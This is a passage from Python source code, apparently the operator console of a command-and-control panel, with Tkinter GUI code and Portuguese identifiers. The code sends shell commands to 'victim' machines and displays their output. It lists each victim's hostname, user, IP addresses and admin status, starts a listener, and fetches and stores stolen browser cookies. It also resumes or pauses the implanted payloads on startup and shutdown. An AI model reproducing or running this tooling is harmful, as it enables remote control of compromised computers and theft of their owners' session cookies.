                {"t":time.time(),"cmd":cmd,"saida":"... aguardando resposta"})
        self._refresh_term()
        self.status(f"enviando → {cmd}")
        def worker():
            saida=_exec_vitima(self._key, cmd)
            ts=time.time()
            with _lock:
                if self._key in sessoes:
                    h=sessoes[self._key]["historico"]
                    # substitui o "aguardando" pelo resultado real
                    for i in range(len(h)-1,-1,-1):
                        if h[i].get("cmd")==cmd and h[i].get("saida","").startswith("..."):
                            h[i]={"t":ts,"cmd":cmd,"saida":saida}; break
            _salvar(self._key)
            self._shell_sig=None
            self.root.after(0,self._refresh_term)
            self.root.after(0,lambda:self.status(f"resposta recebida de {self._key}"))
        threading.Thread(target=worker,daemon=True).start()

    def _limpar_hist(self):
        if not self._key: return
        with _lock: sessoes[self._key]["historico"]=[]
        self._shell_sig=None; self._refresh_term()

    # ── aba sistema ───────────────────────────────────────────────────────────

    def _view_sistema(self):
        if not self._guard(): return
        p=self.centro; self._header(p)
        with _lock: s=dict(sessoes.get(self._key,{}))
        wrap,inner=scroller(p)
        wrap.pack(fill="both",expand=True,padx=16,pady=12)
        campos=[
            ("// IDENTIFICACAO",None),
            ("Hostname",    s.get("hostname","?")),
            ("Usuario",     s.get("usuario","?")),
            ("IP local",    s.get("ip_local","?")),
            ("IP publico",  s.get("ip_publico","?")),
            ("Porta",       str(s.get("porta",4444))),
            ("Admin",       "sim" if s.get("admin") else "nao"),
            ("",None),
            ("// SISTEMA",None),
            ("OS",          s.get("os","?")),
            ("Versao",      s.get("versao","?")),
            ("Arquitetura", s.get("maquina","?")),
            ("",None),
            ("// ATIVIDADE",None),
            ("Cookies",     str(len(s.get("cookies",[])))),
            ("Comandos",    str(len(s.get("historico",[])))),
            ("Conexoes",    str(s.get("conexoes",1))),
            ("Status",      "● ONLINE" if s.get("online") else "○ OFFLINE"),
            ("Visto",       time.strftime("%d/%m/%Y %H:%M:%S",
                            time.localtime(s.get("visto",0)))
                            if s.get("visto") else "?"),
            ("Primeiro",    time.strftime("%d/%m/%Y %H:%M:%S",
                            time.localtime(s.get("primeiro",0)))
                            if s.get("primeiro") else "?"),
        ]
        for lbl,val in campos:
            if val is None:
                if lbl:
                    tk.Label(inner,text=lbl,font=(FONT_MONO,9,"bold"),
                             fg=PURPLE_BRIGHT,bg=PANEL_BLACK,
                             anchor="w").pack(fill="x",pady=(12,4))
                continue
            row=tk.Frame(inner,bg=CARD_BG,highlightbackground=BORDER_DIM,
                         highlightthickness=1,padx=14,pady=8)
            row.pack(fill="x",pady=2)
            tk.Frame(row,bg=INDIGO,width=3).pack(side="left",fill="y",padx=(0,12))
            tk.Label(row,text=f"{lbl:<16}",font=(FONT_MONO,10,"bold"),
                     fg=TEXT_MUTED,bg=CARD_BG,width=16,anchor="w").pack(side="left")
            cor=(SUCCESS if s.get("online") else DANGER) if lbl=="Status" else TEXT_LIGHT
            tk.Label(row,text=val,font=(FONT_MONO,10),fg=cor,bg=CARD_BG,
                     anchor="w").pack(side="left")

    # ── listener ──────────────────────────────────────────────────────────────

    def _toggle_srv(self):
        if self._srv:
            self._srv.shutdown(); self._srv=None
            self._srv_btn.set_text("start"); self._srv_btn.recolor(SUCCESS,filled=True)
            self._srv_lbl.configure(text="OFFLINE",fg=TEXT_MUTED)
            self.status("servidor parado")
        else:
            try:
                self._srv=_start_srv()
                self._srv_btn.set_text("parar"); self._srv_btn.recolor(DANGER,filled=True)
                self._srv_lbl.configure(text=f"LISTENING :{PORTA_LISTEN}",fg=SUCCESS)
                self.status(f"ouvindo em 0.0.0.0:{PORTA_LISTEN}")
            except OSError as e:
                messagebox.showerror("erro",str(e))

    # ── blink ─────────────────────────────────────────────────────────────────

    def _blink(self):
        if self._srv:
            self._pulse=not self._pulse
            self._dot.configure(fg=SUCCESS if self._pulse else _mix(SUCCESS,BG_BLACK,.6))
        else:
            self._dot.configure(fg=BORDER_DIM)
        self.root.after(600,self._blink)

    # ── tick ──────────────────────────────────────────────────────────────────

    def _tick(self):
        agora=time.time()
        with _lock:
            for s in sessoes.values():
                if agora-s.get("visto",0)>90: s["online"]=False
            total=len(sessoes)
            online=sum(1 for s in sessoes.values() if s.get("online"))
        self._v_online.set(str(online)); self._v_hosts.set(str(total))
        # atualiza sessions em background se estiver na aba
        if self._aba=="Sessions": self._refresh_sessions()
        if self._aba=="Terminal" and self._key: self._refresh_term()
        self.root.after(TICK_MS,self._tick)

    # ── utils ─────────────────────────────────────────────────────────────────

    def status(self, t): self._status.set(f"> {t}")
    def copy_text(self, t, m="copiado"):
        self.root.clipboard_clear(); self.root.clipboard_append(t)
        self.root.update(); self.status(m)

# ── entrada ───────────────────────────────────────────────────────────────────

def _ping_todas():
    """Ao subir: pinga sessoes salvas e manda resume nas que responderem."""
    time.sleep(2)  # espera o servidor subir
    with _lock:
        keys = list(sessoes.keys())
    for key in keys:
        resultado = _get_vitima(key, "/ping")
        with _lock:
            if key not in sessoes:
                continue
            if resultado:
                sessoes[key]["online"] = True
                sessoes[key]["visto"]  = time.time()
            else:
                sessoes[key]["online"] = False
        if resultado:
            # manda resume: payload volta a anunciar
            _exec_vitima(key, "__resume__")
            # atualiza cookies em background
            threading.Thread(target=lambda k=key: _fetch_e_salvar(k),
                             daemon=True).start()

def _fetch_e_salvar(key: str):
    cookies = _fetch_cookies(key)
    with _lock:
        if key in sessoes and cookies:
            sessoes[key]["cookies"] = cookies
    _salvar(key)

def _pausar_todas():
    """Ao fechar: manda __pause__ para todas as sessoes online."""
    with _lock:
        keys = [(k, dict(v)) for k, v in sessoes.items() if v.get("online")]
    for key, _ in keys:
        try:
            _exec_vitima(key, "__pause__")
        except Exception:
            pass

import signal as _signal

if __name__ == "__main__":
    _carregar()
    root = tk.Tk()
    app  = C2App(root)

    # pinga sessoes salvas assim que o servidor subir
    threading.Thread(target=_ping_todas, daemon=True).start()

    def _fechar():
        _pausar_todas()
        root.destroy()

    # captura X da janela
    root.protocol("WM_DELETE_WINDOW", _fechar)

    # captura Ctrl+C no terminal
    def _sigint(*_):
        _pausar_todas()
        root.destroy()

    _signal.signal(_signal.SIGINT,  _sigint)
    _signal.signal(_signal.SIGTERM, _sigint)

    root.mainloop()